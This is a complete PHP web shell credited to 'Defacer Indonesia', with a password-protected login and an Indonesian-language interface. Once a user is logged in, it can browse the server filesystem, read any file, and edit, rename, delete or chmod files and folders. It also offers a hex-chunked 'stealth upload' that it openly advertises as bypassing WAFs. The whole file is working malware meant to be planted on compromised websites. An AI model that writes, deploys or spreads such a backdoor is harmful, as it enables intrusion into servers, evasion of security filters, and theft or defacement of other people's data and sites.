<?php
error_reporting(0);
session_start();

// ================== KONFIGURASI PASSWORD ==================
$PASSWORD_HASH = '$2a$12$DQRvDQ8xe3GQJ5ef0GGpN.AdTPCP/NDopg6KSi21IHSuTytawIwNe';

// ================== PROSES LOGIN ==================
if (isset($_POST['login_password'])) {
    if (password_verify($_POST['login_password'], $PASSWORD_HASH)) {
        $_SESSION['logged_in'] = true;
    } else {
        $login_error = 'Password Benar Dek!';
    }
}

// ================== PROSES LOGOUT ==================
if (isset($_GET['logout'])) {
    session_destroy();
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}

// ================== CEK LOGIN ==================
if (empty($_SESSION['logged_in'])) {
    ?>
    <!DOCTYPE HTML>
    <html>
    <head>
        <title>APA CAREK DEK ?</title>
        <link href="https://fonts.googleapis.com/css?family=Kelly+Slab" rel="stylesheet" type="text/css">
        <style>
            body {
                font-family: 'Kelly Slab', sans-serif;
                background-color: black;
                color: lime;
                display: flex;
                justify-content: center;
                align-items: center;
                height: 100vh;
                margin: 0;
                flex-direction: column;
            }
            .login-box {
                border: 2px solid lime;
                padding: 30px 40px;
                border-radius: 10px;
                text-align: center;
                box-shadow: 0 0 20px lime;
            }
            h1 { color: white; font-size: 28px; margin-bottom: 20px; }
            input[type="password"] {
                padding: 10px;
                width: 220px;
                background: black;
                color: lime;
                border: 2px solid lime;
                border-radius: 5px;
                font-family: 'Kelly Slab', sans-serif;
                font-size: 16px;
            }
            input[type="submit"] {
                margin-top: 15px;
                padding: 8px 25px;
                background: black;
                color: lime;
                border: 2px solid lime;
                border-radius: 5px;
                font-family: 'Kelly Slab', sans-serif;
                font-size: 16px;
                cursor: pointer;
            }
            input[type="submit"]:hover {
                background: lime;
                color: black;
            }
            .error { color: red; margin-top: 10px; }
        </style>
    </head>
    <body>
        <div class="login-box">
            <h1>[+] COBAK TES MASUK PREND [+]</h1>
            <form method="POST">
                <input type="password" name="login_password" placeholder="Masukkan Password" required autofocus>
                <br>
                <input type="submit" value="LOGIN">
            </form>
            <?php if (!empty($login_error)) echo '<div class="error">' . $login_error . '</div>'; ?>
        </div>
        <p style="color:grey; margin-top:20px;">&copy; 2021 || Defacer Indonesia</p>
    </body>
    </html>
    <?php
    exit;
}

// ================== ENDPOINT STEALTH UPLOAD (AJAX) ==================
// Dipanggil via fetch() dengan parameter: name, total, index, data (hex)
if (isset($_POST['stealth_upload']) && $_POST['stealth_upload'] == '1') {
    header('Content-Type: application/json');
    
    $name   = isset($_POST['name'])   ? basename($_POST['name']) : '';
    $total  = isset($_POST['total'])  ? intval($_POST['total'])  : 0;
    $index  = isset($_POST['index'])  ? intval($_POST['index'])  : 0;
    $hex    = isset($_POST['data'])   ? $_POST['data']           : '';
    $target = isset($_POST['path'])   ? $_POST['path']           : getcwd();
    
    if ($name === '' || $hex === '') {
        echo json_encode(['ok' => false, 'msg' => 'Data tidak lengkap']);
        exit;
    }
    
    // Decode hex ke binary
    $bin = @hex2bin($hex);
    if ($bin === false) {
        echo json_encode(['ok' => false, 'msg' => 'Hex tidak valid']);
        exit;
    }
    
    // Tentukan file tujuan
    $dest = rtrim($target, '/\\') . DIRECTORY_SEPARATOR . $name;
    
    // Chunk pertama: tulis baru (overwrite). Chunk berikutnya: append.
    $mode = ($index === 0) ? 'wb' : 'ab';
    $fp = @fopen($dest, $mode);
    if (!$fp) {
        echo json_encode(['ok' => false, 'msg' => 'Gagal membuka file tujuan']);
        exit;
    }
    $written = fwrite($fp, $bin);
    fclose($fp);
    
    if ($written === false) {
        echo json_encode(['ok' => false, 'msg' => 'Gagal menulis file']);
        exit;
    }
    
    echo json_encode([
        'ok'    => true,
        'index' => $index,
        'total' => $total,
        'bytes' => $written
    ]);
    exit;
}

// ================== HANDLE NORMAL UPLOAD ==================
$normal_upload_msg = '';
if (isset($_FILES['normal_file']) && $_FILES['normal_file']['error'] === UPLOAD_ERR_OK) {
    $target_dir = isset($_GET['path']) ? $_GET['path'] : getcwd();
    $target_dir = rtrim($target_dir, '/\\');
    $dest = $target_dir . DIRECTORY_SEPARATOR . basename($_FILES['normal_file']['name']);
    if (move_uploaded_file($_FILES['normal_file']['tmp_name'], $dest)) {
        $normal_upload_msg = 'UPLOAD SUKSES: ' . htmlspecialchars(basename($_FILES['normal_file']['name']));
    } else {
        $normal_upload_msg = 'UPLOAD GAGAL!';
    }
}

// ================== FILE MANAGER (KODE ASLI) ==================
echo '<!DOCTYPE HTML>
<html>
<head>
<title>Hmm Hmm HMM</title>
<meta name="description" content="Makan, Makan">
<link href="https://fonts.googleapis.com/css?family=Kelly+Slab" rel="stylesheet" type="text/css">
<link href="https://stackpath.bootstrapcdn.com/font-awesome/4.7.0/css/font-awesome.min.css" rel="stylesheet" type="text/css"/>
<center>
<style type="text/css">
body {
    font-family: Kelly Slab;
    background-color: black;
    color: lime;
    }
#content tr:hover{
    background-color: grey;
    text-shadow:0px 0px 10px #000000;
    }
#content .first{
    color: #000000;
    background-image:url(#);
    }
#content .first:hover{
    background-color: grey;
    text-shadow:0px 0px 1px #ff0000;
    }
table, th, td {
        border-collapse:collapse;
        padding: 5px;
        color: lime;
        }
.table_home, .th_home, .td_home { 
        color: lime;
        border: 2px solid grey;
        padding: 7px;
        }
a{
    font-size: 19px;
    color: #ff00b7;
    text-decoration: none;
    }
a:hover{
    color: white;
    text-shadow:0px 0px 10px #ff0000;
    }
input,select,textarea{
    border: 1px #ffffff solid;
    -moz-border-radius: 5px;
    -webkit-border-radius:5px;
    border-radius:5px;
    }
.close {
    overflow: auto;
    border: 1px solid lime;
    background: lime;
    color: white;
    }
.r {
    float: right;
    text-align: right;
    }
.btn {
    padding:6px 14px;border:none;border-radius:4px;cursor:pointer;
    font-family:Kelly Slab, sans-serif;font-size:14px;
}
.btn-blue { background:#007bff;color:#fff; }
.btn:hover { opacity:0.85; }
</style>
<a href="?"><h1 style="font-family: Kelly Slab; font-size: 35px; color: white;"> XNXX Upload By 1</h1></a> 
<center><b><font face="Courier New" color="white" size="5">[+] Naga Hitam IS Back [+]</font></b></center>
<BODY>

<table width="95%" border="0" cellpadding="0" cellspacing="0" align="left">
<tr><td>';
echo "<tr><td><font color='white'>
<i class='fa fa-user'></i> <td>: <font color='lime'>".$_SERVER['REMOTE_ADDR']."<tr><td><font color='white'>
<i class='fa fa-desktop'></i> <td>: <font color='lime'>".gethostbyname($_SERVER['HTTP_HOST'])." / ".$_SERVER['SERVER_NAME']."<tr><td><font color='white'>
<i class='fa fa-hdd-o'></i> <td>: <font color='lime'>".php_uname()."</font></tr></td></table>";

echo '<table width="95%" border="0" cellpadding="0" cellspacing="0" align="center">
<tr align="center"><td align="center"><br>';

if(isset($_GET['path'])){
$path = $_GET['path'];
}else{
$path = getcwd();
}
$path = str_replace('\\','/',$path);
$paths = explode('/',$path);

foreach($paths as $id=>$pat){
if($pat == '' && $id == 0){
$a = true;
echo '<i class="fa fa-folder-o"></i> : <a href="?path=/">/</a>';
continue;
}
if($pat == '') continue;
echo '<a href="?path=';
for($i=0;$i<=$id;$i++){
echo "$paths[$i]";
if($i != $id) echo "/";
}
echo '">'.$pat.'</a>/';
}

// ============================================================
// ============  DUA METODE UPLOAD (BARU)  ====================
// ============================================================
echo '<br><br><br>
<div style="display:flex;gap:15px;flex-wrap:wrap;margin-bottom:15px;width:95%;margin-left:auto;margin-right:auto;">

    <!-- 1. STEALTH UPLOAD (Hex-Chunked) -->
    <div style="flex:1;min-width:250px;border:1px dashed #007bff;padding:15px;background:#0a1a2a;border-radius:5px;">
        <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:10px;">
            <b style="color:#007bff;">&#128737; Stealth Upload (Hex-Chunked)</b>
            <span style="font-size:11px;color:#aaa;">Bypasses WAF</span>
        </div>
        <input type="file" id="uf" style="width:auto;display:inline-block;color:lime;" multiple>
        <button onclick="upload()" class="btn btn-blue" style="margin-left:5px;">Upload</button>
        <div id="prog_box" style="display:none;margin-top:8px;background:#e8f0fe;border-radius:3px;">
            <div id="bar" style="height:5px;background:#007bff;width:0%;border-radius:3px;transition:width 0.2s;"></div>
        </div>
        <div id="stat" style="font-size:12px;color:#aaa;margin-top:5px;"></div>
    </div>

    <!-- 2. NORMAL UPLOAD (Standard PHP) -->
    <div style="flex:1;min-width:250px;border:1px solid #a72828;padding:15px;background:#0a2a0a;border-radius:5px;">
        <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:10px;">
            <b style="color:#a72828;">&#128228; Normal Upload</b>
            <span style="font-size:11px;color:#aaa;">Standard PHP</span>
        </div>
        <form method="post" enctype="multipart/form-data" style="display:flex;flex-wrap:wrap;align-items:center;gap:8px;">
            <input type="file" name="normal_file" style="flex:1;min-width:150px;color:lime;" required>
            <button type="submit" class="btn" style="background:#a72828;color:#fff;white-space:nowrap;">Upload</button>
        </form>
        <div style="font-size:11px;color:#aaa;margin-top:5px;">
            Max: '.ini_get('upload_max_filesize').' | Supports all file types
        </div>
    </div>

</div>';

if (!empty($normal_upload_msg)) {
    echo '<div style="width:95%;margin:0 auto 10px auto;padding:8px;border:1px solid #a72828;border-radius:5px;background:#0a2a0a;color:#7CFC00;">'.htmlspecialchars($normal_upload_msg).'</div>';
}

// ============================================================
// ============  AKHIR DUA METODE UPLOAD  =====================
// ============================================================

// ================== TOMBOL LOGOUT ==================
echo '<tr><td align="center">
<form method="GET" style="margin-top:10px;">
<input type="submit" name="logout" value="LOGOUT" style="width:100px;height:27px;font-family:Kelly Slab;font-size:15;background:black;color:red;border:2px solid red;border-radius:5px;cursor:pointer;"/>
</form>
</td></tr>';

if(isset($_GET['filesrc'])){
echo "<tr><td>files >> ";
echo htmlspecialchars($_GET['filesrc']);
echo '</tr></td></table><br />';
echo('<textarea style="font-size: 8px; border: 1px solid white; background-color: black; color: white; width: 100%;height: 1200px;" readonly> '.htmlspecialchars(file_get_contents($_GET['filesrc'])).'</textarea>');
}elseif(isset($_GET['option']) && $_POST['opt'] != 'delete'){
echo '</table><br /><center>'.htmlspecialchars($_POST['path']).'<br /><br />';

// Chmod
if($_POST['opt'] == 'chmod'){
if(isset($_POST['perm'])){
if(chmod($_POST['path'],octdec($_POST['perm']))){
echo '<br><br><font color="lime">CHANGE PERMISSION SUCCESS !!</font><br/>';
}else{
echo '<script>alert("Change Permission Gagal !!")</script>';
}
}
echo '<form method="POST">
Permission : <input name="perm" type="text" size="4" value="'.substr(sprintf('%o', fileperms($_POST['path'])), -4).'" style="width:80px; height: 30px;"/>
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="chmod">
<input type="submit" value="Lanjut" style="width:60px; height: 30px;"/>
</form>';
}

// Buat folder baru
elseif($_POST['opt'] == 'mkdir'){
if(isset($_POST['name']) && !empty($_POST['name'])){
if(mkdir($_POST['path'].'/'.$_POST['name'], 0755)){
echo '<br><br><font color="lime">CREATE FOLDER SUCCESS !!</font><br/>';
}else{
echo '<script>alert("Create Folder Gagal !!")</script>';
}
}
echo '<form method="POST">
New Folder Name : <input name="name" type="text" size="25" value="NewFolder" style="width:300px; height: 30px;"/>
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="mkdir">
<input type="submit" value="Create" style="width:100px; height: 30px;"/>
</form>';
}

// Rename file/folder
elseif($_POST['opt'] == 'rename'){
if(isset($_POST['newname']) && !empty($_POST['newname'])){
$newpath = dirname($_POST['path']).'/'.$_POST['newname'];
if(rename($_POST['path'], $newpath)){
echo '<br><br><font color="lime">CHANGE NAME SUCCESS !!</font><br/>';
$_POST['path'] = $newpath;
}else{
echo '<script>alert("Change Name Gagal !!")</script>';
}
$_POST['name'] = $_POST['newname'];
}
echo '<form method="POST">
New Name : <input name="newname" type="text" size="25" style="width:300px; height:30px;" value="'.htmlspecialchars($_POST['name']).'" />
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="rename">
<input type="submit" value="Rename" style="height:30px; width:100px;" />
</form>';
}

// Edit file
elseif($_POST['opt'] == 'edit'){
if(isset($_POST['src'])){
$fp = fopen($_POST['path'],'w');
if(fwrite($fp,$_POST['src'])){
echo '<br><br><font color="lime">EDIT FILE SUCCESS !!</font><br/>';
}else{
echo '<script>alert("Edit File Gagal !!")</script>';
}
fclose($fp);
}
echo '<form method="POST">
<textarea cols=80 rows=20 name="src" style="font-size: 8px; border: 1px solid white; background-color: black; color: white; width: 100%;height: 1000px;">'.htmlspecialchars(file_get_contents($_POST['path'])).'</textarea><br />
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="edit">
<input type="submit" value="Save" style="height:30px; width:70px;"/>
</form>';
}
echo '</center>';
}else{
echo '</table><br /><center>';

// Delete dir/file
if(isset($_GET['option']) && $_POST['opt'] == 'delete'){
if($_POST['type'] == 'dir'){
if(rmdir($_POST['path'])){
echo '<br><br><font color="lime">DELETE DIR SUCCESS !!</font><br/>';
}else{
echo '<script>alert("Delete Dir Gagal !!")</script>';
}
}
elseif($_POST['type'] == 'file'){
if(unlink($_POST['path'])){
echo '<br><br><font color="lime">DELETE FILE SUCCESS !!</font><br/>';
}else{
echo '<script>alert("Delete File Gagal !!")</script>';
}
}
}

?>
<?php
echo '</center>';
$scandir = scandir($path);
echo '<div id="content"><table width="95%" class="table_home" border="0" cellpadding="3" cellspacing="1" align="center">
<tr class="first">
<th><center>Name</center></th>
<th><center>Size</center></th>
<th><center>Perm</center></th>
<th><center>Options</center></th>
</tr>
<tr>';

// Tampilkan folder
foreach($scandir as $dir){
if(!is_dir("$path/$dir") || $dir == '.' || $dir == '..') continue;
echo "<tr>
<td class=td_home><i class='fa fa-folder-o'></i><a href=\"?path=".urlencode("$path/$dir")."\"> $dir</a></td>
<td class=td_home><center>DIR</center></td>
<td class=td_home><center>";
if(is_writable("$path/$dir")) echo '<font color="#57FF00">';
elseif(!is_readable("$path/$dir")) echo '<font color="#FF0004">';
echo perms("$path/$dir");
if(is_writable("$path/$dir") || !is_readable("$path/$dir")) echo '</font>';

echo "</center></td>
<td class=td_home><center><form method=\"POST\" action=\"?option&path=".urlencode($path)."\">
<select name=\"opt\" style=\"margin-top:6px;width:100px;font-family:Kelly Slab;font-size:15;background:black;color:lime;border:2px solid lime;border-radius:5px\">
<option value=\"\">Action</option>
<option value=\"delete\">Delete</option>
<option value=\"chmod\">Chmod</option>
<option value=\"rename\">Rename</option>
</select>
<input type=\"hidden\" name=\"type\" value=\"dir\">
<input type=\"hidden\" name=\"name\" value=\"".htmlspecialchars($dir)."\">
<input type=\"hidden\" name=\"path\" value=\"".htmlspecialchars("$path/$dir")."\">
<input type=\"submit\" value=\">\" style=\"margin-top:6px;width:27px;font-family:Kelly Slab;font-size:15;background:black;color:lime;border:2px solid lime;border-radius:5px\"/>
</form></center></td>
</tr>";
}

echo '<tr class="first"><td colspan="4"><hr></td></tr>';

// Tombol Create Folder
echo '<tr>
<td class=td_home colspan="4" align="center">
<form method="POST" action="?option">
<i class="fa fa-folder"></i> Create New Folder: 
<input type="text" name="name" value="NewFolder" style="width:200px; height:25px;">
<input type="hidden" name="path" value="'.htmlspecialchars($path).'">
<input type="hidden" name="opt" value="mkdir">
<input type="submit" value="Create" style="height:25px; width:80px;">
</form>
</td>
</tr>';

echo '<tr class="first"><td colspan="4"><hr></td></tr>';

// Tampilkan file
foreach($scandir as $file){
if(!is_file("$path/$file")) continue;
$size = filesize("$path/$file");
if($size >= 1048576){
$size = round($size/1048576,2).' MB';
}elseif($size >= 1024){
$size = round($size/1024,2).' KB';
}else{
$size = $size.' B';
}

echo "<tr>
<td class=td_home><i class='fa fa-file'></i><a href=\"?filesrc=".urlencode("$path/$file")."&path=".urlencode($path)."\"> $file</a></td>
<td class=td_home><center>".$size."</center></td>
<td class=td_home><center>";
if(is_writable("$path/$file")) echo '<font color="#57FF00">';
elseif(!is_readable("$path/$file")) echo '<font color="#FF0004">';
echo perms("$path/$file");
if(is_writable("$path/$file") || !is_readable("$path/$file")) echo '</font>';

echo "</center></td>
<td class=td_home><center><form method=\"POST\" action=\"?option&path=".urlencode($path)."\">
<select name=\"opt\" style=\"margin-top:6px;width:100px;font-family:Kelly Slab;font-size:15;background:black;color:lime;border:2px solid lime;border-radius:5px\">
<option value=\"\">Action</option>
<option value=\"delete\">Delete</option>
<option value=\"edit\">Edit</option>
<option value=\"rename\">Rename</option>
<option value=\"chmod\">Chmod</option>
</select>
<input type=\"hidden\" name=\"type\" value=\"file\">
<input type=\"hidden\" name=\"name\" value=\"".htmlspecialchars($file)."\">
<input type=\"hidden\" name=\"path\" value=\"".htmlspecialchars("$path/$file")."\">
<input type=\"submit\" value=\">\" style=\"margin-top:6px;width:27px;font-family:Kelly Slab;font-size:15;background:black;color:lime;border:2px solid lime;border-radius:5px\"/>
</form></center></td>
</tr>";
}
echo '</table>
</div>';
}
echo '<center><br/><font face="Kelly Slab" color="white" style="text-shadow:0 0 20px #00FAFF, 0 0 5px #00FAFF, 0 0 7px red, 0 0 45px #00FAFF; font-weight:bold: white; font-size:15px">Copyright &copy;2021 || Defacer Indonesia</center>
</body>
</html>';

function perms($file){
$perms = fileperms($file);

if (($perms & 0xC000) == 0xC000) {
$info = 's';
} elseif (($perms & 0xA000) == 0xA000) {
$info = 'l';
} elseif (($perms & 0x8000) == 0x8000) {
$info = '-';
} elseif (($perms & 0x6000) == 0x6000) {
$info = 'b';
} elseif (($perms & 0x4000) == 0x4000) {
$info = 'd';
} elseif (($perms & 0x2000) == 0x2000) {
$info = 'c';
} elseif (($perms & 0x1000) == 0x1000) {
$info = 'p';
} else {
$info = 'u';
}

$info .= (($perms & 0x0100) ? 'r' : '-');
$info .= (($perms & 0x0080) ? 'w' : '-');
$info .= (($perms & 0x0040) ? (($perms & 0x0800) ? 's' : 'x' ) : (($perms & 0x0800) ? 'S' : '-'));

$info .= (($perms & 0x0020) ? 'r' : '-');
$info .= (($perms & 0x0010) ? 'w' : '-');
$info .= (($perms & 0x0008) ? (($perms & 0x0400) ? 's' : 'x' ) : (($perms & 0x0400) ? 'S' : '-'));

$info .= (($perms & 0x0004) ? 'r' : '-');
$info .= (($perms & 0x0002) ? 'w' : '-');
$info .= (($perms & 0x0001) ? (($perms & 0x0200) ? 't' : 'x' ) : (($perms & 0x0200) ? 'T' : '-'));

return $info;
}
?>

<!-- ================== JAVASCRIPT STEALTH UPLOAD ================== -->
<script>
const CHUNK_SIZE = 64 * 1024; // 64 KB per chunk

function toHex(buffer) {
    const bytes = new Uint8Array(buffer);
    let hex = '';
    for (let i = 0; i < bytes.length; i++) {
        hex += bytes[i].toString(16).padStart(2, '0');
    }
    return hex;
}

async function upload() {
    const input = document.getElementById('uf');
    const stat  = document.getElementById('stat');
    const bar   = document.getElementById('bar');
    const box   = document.getElementById('prog_box');

    if (!input.files || input.files.length === 0) {
        alert('Pilih file dulu!');
        return;
    }

    box.style.display = 'block';
    const totalFiles = input.files.length;

    for (let f = 0; f < totalFiles; f++) {
        const file = input.files[f];
        const totalChunks = Math.ceil(file.size / CHUNK_SIZE);
        stat.textContent = `Uploading ${file.name} (${f+1}/${totalFiles})...`;

        for (let i = 0; i < totalChunks; i++) {
            const start = i * CHUNK_SIZE;
            const end   = Math.min(start + CHUNK_SIZE, file.size);
            const blob  = file.slice(start, end);
            const buf   = await blob.arrayBuffer();
            const hex   = toHex(buf);

            const fd = new FormData();
            fd.append('stealth_upload', '1');
            fd.append('name', file.name);
            fd.append('total', totalChunks);
            fd.append('index', i);
            fd.append('data', hex);
            // Kirim path tujuan (folder saat ini) — diambil dari URL
            const urlParams = new URLSearchParams(window.location.search);
            fd.append('path', urlParams.get('path') || '');

            try {
                const res = await fetch('', { method: 'POST', body: fd });
                const json = await res.json();
                if (!json.ok) {
                    stat.textContent = `Gagal chunk ${i}: ${json.msg}`;
                    return;
                }
            } catch (e) {
                stat.textContent = `Error chunk ${i}: ${e.message}`;
                return;
            }

            const pct = Math.round(((i + 1) / totalChunks) * 100);
            bar.style.width = pct + '%';
        }

        stat.textContent = `✅ ${file.name} selesai diupload!`;
    }

    // Reload halaman agar file muncul di list
    setTimeout(() => location.reload(), 800);
}
</script>
</BODY>
</HTML>